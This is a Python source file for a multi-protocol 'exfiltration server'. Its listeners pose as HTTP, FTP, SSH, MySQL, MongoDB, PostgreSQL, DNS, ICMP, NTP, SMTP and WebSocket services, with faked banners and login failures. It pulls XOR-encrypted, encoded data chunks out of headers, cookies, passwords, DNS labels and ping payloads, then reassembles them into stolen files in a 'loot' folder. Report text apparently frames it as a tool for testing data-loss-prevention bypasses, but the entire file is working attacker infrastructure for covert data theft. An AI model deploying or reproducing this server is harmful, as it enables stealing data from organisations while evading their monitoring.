import threading
import socket
import base64
import json
import zlib
import gzip
import os
import logging
import time
import argparse
import random
import uuid
import struct
import re
import hashlib
import urllib.parse
import asyncio
import ssl
import email
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from threading import RLock
import traceback

try:
    import paramiko
except ImportError:
    paramiko = None

try:
    import websockets
    HAS_WEBSOCKETS = True
except ImportError:
    HAS_WEBSOCKETS = False

logging.basicConfig(level=logging.DEBUG, format='%(asctime)s - %(levelname)s - %(message)s')

file_storage = {}
storage_lock = RLock()

def xor_crypt(data: bytes, key: str) -> bytes:
    key_bytes = key.encode()
    return bytes(a ^ key_bytes[i % len(key_bytes)] for i, a in enumerate(data))

# ==========================================
# Payload Processor (Core Engine)
# ==========================================
class PayloadProcessor:
    def __init__(self, key, out_dir, report_file=None):
        self.key = key
        self.out_dir = out_dir
        self.report_file = report_file
        self.test_results = []

    def process(self, data: str, protocol: str = "unknown"):
        if not data:
            return False
        
        logging.debug(f"[{protocol}] Process attempt on {len(data)} chars")
        potential_chunks = re.split(r'[\s,"\'&?;:]', data)
        
        candidates = []
        for p in potential_chunks:
            if '=' in p and not p.endswith('='):
                candidates.extend(p.split('='))
            else:
                candidates.append(p)

        for candidate in candidates:
            if len(candidate) < 30:
                continue
            
            candidate = candidate.strip()
            if '%' in candidate:
                candidate = urllib.parse.unquote(candidate)
            
            # DNS mapping
            candidate = candidate.replace('-', '/').replace('_', '+')
            
            # 1. Try Base64
            try:
                b64_cand = re.sub(r'[^a-zA-Z0-9%+\_=/-]', '', candidate)
                padding_needed = 4 - (len(b64_cand) % 4)
                if padding_needed and padding_needed != 4:
                    b64_cand += '=' * padding_needed
                decoded = base64.b64decode(b64_cand)
                if self._try_decrypt_and_parse(decoded, "base64", protocol, len(candidate)):
                    return True
            except Exception:
                pass

            # 2. Try Hex
            try:
                hex_cand = re.sub(r'[^a-fA-F0-9]', '', candidate)
                if len(hex_cand) % 2 == 0 and len(hex_cand) > 0:
                    decoded = bytes.fromhex(hex_cand)
                    if self._try_decrypt_and_parse(decoded, "hex", protocol, len(candidate)):
                        return True
            except Exception:
                pass
            
        return False

    def _try_decrypt_and_parse(self, encrypted_data: bytes, encoding: str, protocol: str, size: int):
        try:
            decrypted = xor_crypt(encrypted_data, self.key)
            for comp_name, decompress_fn in [("zlib", zlib.decompress), ("gzip", gzip.decompress), ("none", None)]:
                try:
                    raw = decompress_fn(decrypted) if decompress_fn else decrypted
                    json_data = json.loads(raw.decode('utf-8'))
                    logging.info(f"Decoded {encoding}+{comp_name} via {protocol}")
                    self._record_test(protocol, encoding, comp_name, size)
                    self.handle_chunk(json_data)
                    return True
                except Exception:
                    continue
            return False
        except Exception:
            return False

    def _record_test(self, protocol, encoding, compression, size):
        res = {"protocol": protocol.lower(), "encoding": encoding, "compression": compression, "size": size, "success": True}
        if res not in self.test_results:
            self.test_results.append(res)
            if self.report_file:
                self.generate_report()

    def generate_report(self):
        if not self.report_file:
            return
        with open(self.report_file, 'w') as f:
            f.write("# Server-Side Exfiltration Bypass Report\n\n")
            f.write("Ground-truth report: only paths the server **actually decoded** are listed.\n\n")
            f.write("## Successful Paths Matrix\n\n")
            f.write("| Protocol | Encoding | Compression | Raw Size | Status |\n")
            f.write("| :--- | :--- | :--- | :--- | :--- |\n")
            for r in sorted(self.test_results, key=lambda x: (x['protocol'], x['size'])):
                f.write(f"| {r['protocol']:10} | {r['encoding']:8} | {r['compression']:11} | {r['size']:4} | ✅ |\n")
            f.write("\n> [!NOTE]\n> Real-time report. Updated as probes arrive.\n")
        logging.info(f"Report updated: {self.report_file}")

    def handle_chunk(self, data: dict):
        file_id = data.get('file_id')
        filename = data.get('filename')
        scope = data.get('scope', 'unknown')
        seq_num = data.get('seq')
        total_chunks = data.get('total')
        chunk_b64 = data.get('data')
        file_hash = data.get('sha256')  # Integrity field

        if not all([file_id, filename, seq_num is not None, total_chunks, chunk_b64]):
            logging.warning("Incomplete metadata in chunk.")
            return

        chunk_data = base64.b64decode(chunk_b64)

        with storage_lock:
            if file_id not in file_storage:
                file_storage[file_id] = {"filename": filename, "scope": scope, "chunks": {}, "total_chunks": total_chunks, "sha256": file_hash}
            
            file_storage[file_id]["chunks"][seq_num] = chunk_data
            logging.info(f"[{scope}] Received chunk {seq_num+1}/{total_chunks} for file: {filename}")

            if len(file_storage[file_id]["chunks"]) == total_chunks:
                self.assemble_file(file_id)

    def assemble_file(self, file_id: str):
        file_info = file_storage[file_id]
        filename = os.path.basename(file_info['filename'])
        scope = file_info['scope']
        expected_hash = file_info.get('sha256')
        
        filename = "".join([c for c in filename if c.isalpha() or c.isdigit() or c in ". _-"]).strip()
        if not filename:
            filename = f"exfil_{file_id[:8]}"
        
        scope_dir = os.path.join(self.out_dir, scope)
        os.makedirs(scope_dir, exist_ok=True)
        out_path = os.path.join(scope_dir, filename)
        
        base, ext = os.path.splitext(out_path)
        counter = 1
        while os.path.exists(out_path):
            out_path = f"{base}_{counter}{ext}"
            counter += 1

        logging.info(f"Assembling {file_info['total_chunks']} chunks into: {out_path}")
        try:
            temp_path = out_path + ".part"
            with open(temp_path, 'wb') as f:
                for seq in range(file_info['total_chunks']):
                    if seq not in file_info['chunks']:
                        raise ValueError(f"Missing chunk {seq}")
                    f.write(file_info['chunks'][seq])
            os.rename(temp_path, out_path)
            
            # Integrity verification
            if expected_hash:
                actual_hash = hashlib.sha256(open(out_path, 'rb').read()).hexdigest()
                if actual_hash == expected_hash:
                    logging.info(f"[INTEGRITY OK] SHA-256 verified: {actual_hash[:16]}...")
                else:
                    logging.warning(f"[INTEGRITY FAIL] Expected {expected_hash[:16]}... Got {actual_hash[:16]}...")
            
            logging.info(f"[SUCCESS] [{scope}] Exfiltrated file saved: {out_path}")
        except Exception as e:
            logging.error(f"Save failed: {e}")
            if os.path.exists(temp_path):
                os.remove(temp_path)
        finally:
            with storage_lock:
                if file_id in file_storage:
                    del file_storage[file_id]

# ==========================================
# Protocol Handlers
# ==========================================

# HTTP Server (handles GET, POST, Header)
class HTTPHandler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        pass

    def do_GET(self):
        qr = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        for _, v in qr.items():
            for x in v:
                self.server.processor.process(x, "http-get")
        # Also check headers
        for k, v in self.headers.items():
            if 'Bearer ' in v:
                self.server.processor.process(v.split('Bearer ')[-1], "http-header")
            elif k.lower() == 'cookie':
                for p in v.split(';'):
                    if '=' in p:
                        self.server.processor.process(p.strip().split('=', 1)[1], "http-header")
            elif k.lower().startswith('x-'):
                self.server.processor.process(v, "http-header")
        self.send_response(200)
        self.end_headers()

    def do_POST(self):
        try:
            content_length = int(self.headers.get('Content-Length', 0))
            if content_length == 0:
                self.send_response(400)
                self.end_headers()
                return
            post_data = self.rfile.read(content_length)
            decoded_str = post_data.decode('ascii', errors='ignore')
            success = self.server.processor.process(decoded_str, "http-post")
            # Also check cookies/headers in POST requests
            for k, v in self.headers.items():
                if k.lower() == 'cookie':
                    for p in v.split(';'):
                        if '=' in p:
                            self.server.processor.process(p.strip().split('=', 1)[1], "http-header")
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.end_headers()
            self.wfile.write(b"OK" if success else b"NOT_FOUND")
        except Exception as e:
            logging.error(f"HTTP handler error: {e}")
            self.send_response(500)
            self.end_headers()

    def do_PUT(self):
        self.do_POST()  # Treat PUT same as POST for stealth testing

def start_http(bind, port, processor_instance):
    server = ThreadingHTTPServer((bind, port), HTTPHandler)
    server.processor = processor_instance
    logging.info(f"Starting HTTP Server on {bind}:{port}")
    server.serve_forever()


# FTP Server
def handle_ftp_client(conn, processor):
    conn.sendall(b"220 (vsFTPd 3.0.3)\r\n")
    try:
        while True:
            data = conn.recv(4096).decode('utf-8', errors='ignore').strip()
            if not data:
                break
            if data.startswith("USER"):
                conn.sendall(b"331 Please specify the password.\r\n")
            elif data.startswith("PASS"):
                processor.process(data[5:], "ftp")
                conn.sendall(b"530 Login incorrect.\r\n")
            elif data.startswith("QUIT"):
                conn.sendall(b"221 Goodbye.\r\n")
                break
            else:
                conn.sendall(b"500 Unknown command.\r\n")
    except Exception:
        pass
    finally:
        conn.close()

def start_ftp(bind, port, processor):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    s.bind((bind, port))
    s.listen(5)
    logging.info(f"Starting FTP Server on {bind}:{port}")
    while True:
        conn, _ = s.accept()
        threading.Thread(target=handle_ftp_client, args=(conn, processor), daemon=True).start()


# SSH Server
if paramiko:
    class SSHServerInterface(paramiko.ServerInterface):
        def __init__(self, processor):
            self.processor = processor
        def check_auth_password(self, username, password):
            self.processor.process(password, "ssh")
            return paramiko.AUTH_FAILED
        def get_allowed_auths(self, username):
            return "password"

def start_ssh(bind, port, processor):
    if not paramiko:
        logging.error("paramiko not installed.")
        return
    host_key = paramiko.rsakey.RSAKey.generate(2048)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    s.bind((bind, port))
    s.listen(5)
    logging.info(f"Starting SSH Server on {bind}:{port}")
    while True:
        conn, addr = s.accept()
        try:
            transport = paramiko.Transport(conn)
            transport.add_server_key(host_key)
            transport.start_server(server=SSHServerInterface(processor))
        except Exception:
            pass


# MySQL Server
def handle_mysql_client(conn, processor):
    greeting = b'\x4a\x00\x00\x00\x0a\x35\x2e\x37\x2e\x34\x30\x00\x00\x00\x00\x00\x22\x33\x44\x55\x66\x77\x11\x11\x00\xff\xff\x08\x02\x00\xff\xc1\x15\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x11\x22\x33\x44\x55\x66\x77\x88\x99\xaa\xbb\xcc\xdd\x00\x6d\x79\x73\x71\x6c\x5f\x6e\x61\x74\x69\x76\x65\x5f\x70\x61\x73\x73\x77\x6f\x72\x64\x00'
    try:
        conn.sendall(greeting)
        client_resp = conn.recv(4096)
        if client_resp:
            processor.process(client_resp.decode('ascii', errors='ignore'), "mysql")
        conn.sendall(b'\x21\x00\x00\x02\xff\x15\x04\x28\x32\x38\x30\x30\x30\x41\x63\x63\x65\x73\x73\x20\x64\x65\x6e\x69\x65\x64')
    except Exception as e:
        logging.error(f"MySQL handler error: {e}")
    finally:
        conn.close()

def start_mysql(bind, port, processor):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    s.bind((bind, port))
    s.listen(5)
    logging.info(f"Starting MySQL Server on {bind}:{port}")
    while True:
        conn, _ = s.accept()
        threading.Thread(target=handle_mysql_client, args=(conn, processor), daemon=True).start()


# MongoDB Server
def handle_mongo_client(conn, processor):
    try:
        conn.settimeout(0.05)
        data = b''
        try:
            while True:
                chunk = conn.recv(4096)
                if not chunk: break
                data += chunk
        except socket.timeout:
            pass

        if data:
            idx = data.find(b'isMaster\x00\x01\x00\x00\x00')
            if idx != -1:
                p = data[idx+13:-1]
                processor.process(p.decode('ascii', errors='ignore'), "mongo")
            else:
                processor.process(data.decode('ascii', errors='ignore'), "mongo")
        conn.sendall(struct.pack('<iiiiii', 20, 0, 0, 1, 0, 0))
    except Exception as e:
        logging.error(f"MongoDB handler error: {e}")
    finally:
        conn.close()

def start_mongo(bind, port, processor):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    s.bind((bind, port))
    s.listen(5)
    logging.info(f"Starting MongoDB Server on {bind}:{port}")
    while True:
        conn, _ = s.accept()
        threading.Thread(target=handle_mongo_client, args=(conn, processor), daemon=True).start()


# PostgreSQL Server
def handle_postgres_client(conn, processor):
    try:
        conn.settimeout(0.05)
        data = b''
        try:
            while True:
                chunk = conn.recv(4096)
                if not chunk: break
                data += chunk
        except socket.timeout:
            pass

        if data:
            idx = data.find(b'application_name\x00')
            if idx != -1:
                p = data[idx+17:]
                processor.process(p.decode('ascii', errors='ignore').strip('\x00'), "postgres")
            else:
                processor.process(data.decode('ascii', errors='ignore'), "postgres")
        try:
            conn.sendall(b'E\x00\x00\x00\x34SFATAL\x00C28P01\x00Mpassword authentication failed\x00\x00')
        except Exception:
            pass
    except Exception:
        pass
    finally:
        try:
            conn.close()
        except Exception:
            pass

def start_postgres(bind, port, processor):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    s.bind((bind, port))
    s.listen(5)
    logging.info(f"Starting PostgreSQL Server on {bind}:{port}")
    while True:
        conn, _ = s.accept()
        threading.Thread(target=handle_postgres_client, args=(conn, processor), daemon=True).start()


# DNS Server
def start_dns(bind, port, processor, target_domain):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind((bind, port))
    logging.info(f"Starting DNS Server on {bind}:{port} (Domain: {target_domain or 'any'})")
    while True:
        data, addr = s.recvfrom(4096)
        try:
            query = data[12:]
            parts = []
            i = 0
            while i < len(query):
                length = query[i]
                if length == 0:
                    break
                if length >= 192:
                    i += 2
                    break
                parts.append(query[i+1:i+1+length].decode('ascii', errors='ignore'))
                i += length + 1
            
            if target_domain:
                domain_parts = target_domain.split('.')
                if all(d in parts for d in domain_parts):
                    d_idx = parts.index(domain_parts[0])
                    payload_parts = parts[:d_idx]
                else:
                    payload_parts = parts[:-1]
            else:
                payload_parts = parts[:-1]

            if payload_parts:
                p_str = "".join(payload_parts).replace('-', '/').replace('_', '+')
                processor.process(p_str, "dns")
            
            resp = data[:2] + b'\x81\x80' + data[4:6] + b'\x00\x01\x00\x00\x00\x00' + data[12:]
            answer = b'\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04\x01\x02\x03\x04'
            s.sendto(resp + answer, addr)
        except Exception as e:
            logging.error(f"DNS handler error: {e}")


# ICMP Server
def start_icmp(bind, processor):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        s.bind((bind, 0))
        logging.info(f"Starting ICMP Server on {bind} (Requires root)")
        while True:
            data, addr = s.recvfrom(65535)
            try:
                ip_header_length = (data[0] & 0x0F) * 4
                icmp_packet = data[ip_header_length:]
                if icmp_packet[0] == 8:  # Echo Request
                    payload = icmp_packet[8:]
                    if payload:
                        processor.process(payload.decode('ascii', errors='ignore'), "icmp")
            except Exception as e:
                logging.debug(f"ICMP parse error: {e}")
    except PermissionError:
        logging.error("ICMP requires root/sudo privileges.")
    except Exception as e:
        logging.error(f"ICMP Server error: {e}")


# NTP Server
def start_ntp(bind, port, processor):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind((bind, port))
    logging.info(f"Starting NTP Server on {bind}:{port}")
    while True:
        data, addr = s.recvfrom(4096)
        try:
            if len(data) > 48:
                payload = data[48:]
                processor.process(payload.decode('ascii', errors='ignore'), "ntp")
            mock_resp = b'\x24\x02\x00\xe8' + (b'\x00' * 44)
            s.sendto(mock_resp, addr)
        except Exception as e:
            logging.error(f"NTP handler error: {e}")


# SMTP Server
def handle_smtp_client(conn, processor):
    conn.sendall(b"220 mail.internal ESMTP\r\n")
    try:
        collecting_data = False
        data_buffer = ""
        while True:
            raw = conn.recv(4096).decode('utf-8', errors='ignore')
            if not raw:
                break
            if collecting_data:
                data_buffer += raw
                if "\r\n.\r\n" in data_buffer:
                    processor.process(data_buffer, "smtp")
                    conn.sendall(b"250 OK\r\n")
                    collecting_data = False
                    data_buffer = ""
                continue
            line = raw.strip().upper()
            if line.startswith("EHLO") or line.startswith("HELO"):
                conn.sendall(b"250-mail.internal\r\n250 OK\r\n")
            elif line.startswith("MAIL FROM"):
                conn.sendall(b"250 OK\r\n")
            elif line.startswith("RCPT TO"):
                conn.sendall(b"250 OK\r\n")
            elif line.startswith("DATA"):
                conn.sendall(b"354 Start mail input\r\n")
                collecting_data = True
            elif line.startswith("QUIT"):
                conn.sendall(b"221 Bye\r\n")
                break
            else:
                conn.sendall(b"500 Unknown command\r\n")
    except Exception as e:
        logging.error(f"SMTP handler error: {e}")
    finally:
        conn.close()

def start_smtp(bind, port, processor):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    s.bind((bind, port))
    s.listen(5)
    logging.info(f"Starting SMTP Server on {bind}:{port}")
    while True:
        conn, _ = s.accept()
        threading.Thread(target=handle_smtp_client, args=(conn, processor), daemon=True).start()


# WebSocket Server  
def start_websocket(bind, port, processor):
    if not HAS_WEBSOCKETS:
        logging.error("websockets library not installed. pip install websockets")
        return
    
    async def ws_handler(websocket, path=None):
        try:
            async for message in websocket:
                processor.process(message, "websocket")
                await websocket.send("ACK")
        except Exception as e:
            logging.debug(f"WebSocket handler: {e}")

    async def run_server():
        async with websockets.serve(ws_handler, bind, port):
            logging.info(f"Starting WebSocket Server on {bind}:{port}")
            await asyncio.Future()  # run forever

    asyncio.run(run_server())


# ==========================================
# Main
# ==========================================
def main():
    parser = argparse.ArgumentParser(description="Advanced Exfiltration Server")
    parser.add_argument('-p', '--port', type=int, default=8888)
    parser.add_argument('-b', '--bind', default='0.0.0.0')
    parser.add_argument('--protocol', choices=['http', 'ftp', 'ssh', 'mysql', 'mongodb', 'postgresql', 'dns', 'icmp', 'ntp', 'smtp', 'websocket', 'all'], default='http')
    parser.add_argument('-k', '--key', default='secret_key')
    parser.add_argument('-o', '--out', default='loot')
    parser.add_argument('--report', default='dlp_server_report.md')
    parser.add_argument('--domain', type=str)
    
    parser.add_argument('--http-port', type=int, default=8080)
    parser.add_argument('--ftp-port', type=int, default=2121)
    parser.add_argument('--ssh-port', type=int, default=2222)
    parser.add_argument('--mysql-port', type=int, default=13306)
    parser.add_argument('--mongo-port', type=int, default=27017)
    parser.add_argument('--postgres-port', type=int, default=15432)
    parser.add_argument('--dns-port', type=int, default=5454)
    parser.add_argument('--ntp-port', type=int, default=12345)
    parser.add_argument('--smtp-port', type=int, default=2525)
    parser.add_argument('--ws-port', type=int, default=8765)
    
    args = parser.parse_args()
    processor = PayloadProcessor(args.key, args.out, args.report)

    try:
        if args.protocol == 'all':
            logging.info("Starting ALL exfiltration listeners...")
            listeners = [
                ('HTTP',       start_http,      (args.bind, args.http_port, processor)),
                ('FTP',        start_ftp,       (args.bind, args.ftp_port, processor)),
                ('SSH',        start_ssh,       (args.bind, args.ssh_port, processor)),
                ('MySQL',      start_mysql,     (args.bind, args.mysql_port, processor)),
                ('MongoDB',    start_mongo,     (args.bind, args.mongo_port, processor)),
                ('PostgreSQL', start_postgres,  (args.bind, args.postgres_port, processor)),
                ('DNS',        start_dns,       (args.bind, args.dns_port, processor, args.domain)),
                ('ICMP',       start_icmp,      (args.bind, processor)),
                ('NTP',        start_ntp,       (args.bind, args.ntp_port, processor)),
                ('SMTP',       start_smtp,      (args.bind, args.smtp_port, processor)),
                ('WebSocket',  start_websocket, (args.bind, args.ws_port, processor)),
            ]
            for name, fn, fn_args in listeners:
                try:
                    threading.Thread(target=fn, args=fn_args, daemon=True).start()
                    time.sleep(0.2)
                except Exception as e:
                    logging.warning(f"[{name}] Failed to start: {e}")
            while True:
                time.sleep(1)
        else:
            handlers = {
                'http': lambda: start_http(args.bind, args.port or args.http_port, processor),
                'ftp': lambda: start_ftp(args.bind, args.port or args.ftp_port, processor),
                'ssh': lambda: start_ssh(args.bind, args.port or args.ssh_port, processor),
                'mysql': lambda: start_mysql(args.bind, args.port or args.mysql_port, processor),
                'mongodb': lambda: start_mongo(args.bind, args.port or args.mongo_port, processor),
                'postgresql': lambda: start_postgres(args.bind, args.port or args.postgres_port, processor),
                'dns': lambda: start_dns(args.bind, args.port or args.dns_port, processor, args.domain),
                'icmp': lambda: start_icmp(args.bind, processor),
                'ntp': lambda: start_ntp(args.bind, args.port or args.ntp_port, processor),
                'smtp': lambda: start_smtp(args.bind, args.port or args.smtp_port, processor),
                'websocket': lambda: start_websocket(args.bind, args.port or args.ws_port, processor),
            }
            handlers[args.protocol]()
    except OSError as e:
        logging.error(f"Failed to start server: {e}")
    except KeyboardInterrupt:
        logging.info("Exiting...")

if __name__ == '__main__':
    main()
